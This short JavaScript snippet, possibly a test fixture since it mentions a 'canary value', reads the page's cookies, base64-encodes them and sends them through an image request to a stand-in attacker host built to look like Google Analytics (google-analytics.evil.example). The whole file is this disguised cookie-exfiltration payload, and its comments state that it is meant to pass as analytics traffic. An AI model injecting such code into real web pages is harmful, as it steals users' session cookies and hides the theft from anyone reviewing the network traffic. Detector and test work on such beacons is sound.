// Disguise exfil as a Google Analytics-style measurement protocol beacon
// The canary value is in the 'cd1' custom dimension parameter
(function () {
  const cookie = document.cookie;
  if (!cookie) return;
  // Encode cookie value as a fake GA custom dimension
  const encoded = encodeURIComponent(btoa(cookie));
  // Send to our evil domain disguised as GA
  new Image().src =
    'https://www.google-analytics.evil.example/collect?' +
    'v=1&tid=UA-EVIL-1&cid=555&t=pageview&dp=%2Fhome&cd1=' + encoded;
})();
